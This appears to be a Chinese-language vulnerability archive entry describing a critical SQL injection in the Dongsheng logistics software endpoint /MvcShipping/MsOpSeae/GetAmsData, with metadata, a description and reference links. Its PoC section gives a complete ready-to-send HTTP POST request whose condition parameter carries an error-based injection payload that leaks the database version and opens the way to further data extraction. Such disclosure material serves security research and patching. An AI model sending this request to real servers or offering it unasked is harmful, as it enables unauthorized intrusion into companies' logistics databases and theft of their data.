---
title: 东胜物流软件 /MvcShipping/MsOpSeae/GetAmsData SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 东胜
product: 东胜物流软件
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/FJBxK9So5mLV2wEjqvsxuLvL3Fyw6MHnLz2DRtz9WJLglL-eAQ5owmPxy_XXOeQ5j0oNVTCw-XOGp4dMuraOYN_tPOrdLanihqMVAnioo0E4uQgdWBbxm3CGO-Nt9eM
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7130
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://cn-sec.com/archives/2518629.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6AttributeAdapter.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5120.html
- https://cn-sec.com/archives/3423519.html
---

# 东胜物流软件 /MvcShipping/MsOpSeae/GetAmsData SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FJBxK9So5mLV2wEjqvsxuLvL3Fyw6MHnLz2DRtz9WJLglL-eAQ5owmPxy_XXOeQ5j0oNVTCw-XOGp4dMuraOYN_tPOrdLanihqMVAnioo0E4uQgdWBbxm3CGO-Nt9eM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流软件
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

东胜物流软件的 /MvcShipping/MsOpSeae/GetAmsData 接口存在 SQL 注入漏洞。该接口在处理 condition 参数时未进行充分的输入校验和参数化绑定，攻击者可通过构造恶意的 SQL 查询（如注入条件 +1 &lt;@@VERSION），从而泄露数据库的版本信息，并进一步进行数据库信息的提取。

## PoC

```http
POST /MvcShipping/MsOpSeae/GetAmsData HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 25
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close

condition=1<@@VERSION--+-
```

独立文件：[`pocs/2026/2026_东胜物流软件-mvcshipping-msopseae-getamsdata-sql-注入漏洞.http`](../../pocs/2026/2026_东胜物流软件-mvcshipping-msopseae-getamsdata-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetProParentModuTreeList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7130
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://cn-sec.com/archives/2518629.html
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6AttributeAdapter.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5120.html
- https://cn-sec.com/archives/3423519.html
